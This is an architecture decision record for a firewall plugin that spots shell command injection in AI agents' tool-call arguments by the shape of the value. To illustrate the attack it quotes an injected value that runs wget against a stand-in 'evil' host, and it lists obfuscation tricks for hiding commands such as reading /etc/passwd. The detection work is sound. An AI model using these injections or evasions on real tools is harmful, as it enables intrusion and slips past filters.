# ADR-0090: a command injection is recognised by its form

- Status: Accepted (built 2026-12-29)
- Date: 2026-12-29
- Related: ADR-0005 (Coraza and CRS), ADR-0089 (programs in tool calls), threats
  T314 and T324

## Context

The rule set knows command injection from lists of attack strings and program
names, and four of its Unix rules are off in a tool call, where they flagged
every shell command. So the textbook attack on an agent's tool,
`{"host": "127.0.0.1; wget http://evil/x"}`, passed. A rule written from one
public payload list raised that list from 355 to 418 of 496 and moved nothing on
a list it was not written from. More rules of that kind would do the same again.

## Decision

The Coraza plugin reads the form of a value with a small shell reader
(`plugins/coraza-detector/detector/shellform.go`). It reports `CG-CODE-001` when
two things hold together:

1. **The value ends the word it is put into**: a separator, a line break,
   `$(`, a backtick, `<(`. It is read as bare, inside single quotes and inside
   double quotes, because the command line it lands in is not known, and once
   more for each encoding on it (percent codes twice, form spaces, escapes of a
   string literal).
2. **What follows is something a shell runs**: a program with the arguments of a
   command (an option, a path, an address, a quoted text), a program that says
   something alone (`id`), a program's path, a cmdlet, or a name built to hide
   one (quotes and carets inside it, `${PATH:0:1}`, `/???/c?t`, `$'\x69\x64'`,
   `{cat,/etc/passwd}`, `${IFS}`). A program nobody listed counts by its options.

Which argument it is decides how much is excused:

- An argument that a tool declares as a command or a program (`command`, `cmd`,
  `script`, `code`, names that end in them, the items of `args`) is not read:
  a separator is syntax there, and the guard judges what the command does.
- The text of a file (`content`, `new_string`) is not read either.
- An argument that holds one name (`host`, `path`, `url`, `branch`) excuses
  nothing. In any other argument, more than three words before the separator make
  the value a sentence, and more than three lines make it a document.
- A prompt, a reply or a tool result is read only when it is one line that starts
  with the separator, or has one word before it.

**A command alone is not an injection.** `ls`, `id` or `cat /etc/passwd` as a
value breaks out of nothing. It does harm only in an argument that is run, and
that argument is the case above.

The names of programs come from the rule set's own list, so a CRS update is an
update here. Only words that are English too are listed by hand. The time is
linear in the length of the value (`TestInjectionIsLinear`), the reader does not
recurse, and `FuzzInjection` runs on it.

## Consequences

- It adds findings and removes none: the rules of CRS apply as before, with their
  false alarms. (Changed by
  [ADR-0094](0094-a-character-that-changes-no-structure-is-data.md): some of those
  rules now count only where the reader or the structure of the value agrees.)
- A whole command line in an argument with a neutral name (`value`, `step`) is
  reported. Rename the argument, or set `CG-CODE-001` to `flag` for the tool.
- What an attacker can still do is in the
  [known gaps](../known-gaps.md#command-injection-the-form-does-not-show).
- Rejected: turning the four CRS rules on again outside command arguments. They
  match any value that begins with one of a few hundred names, English words among
  them. Rejected: more patterns from public lists, for the reason above.
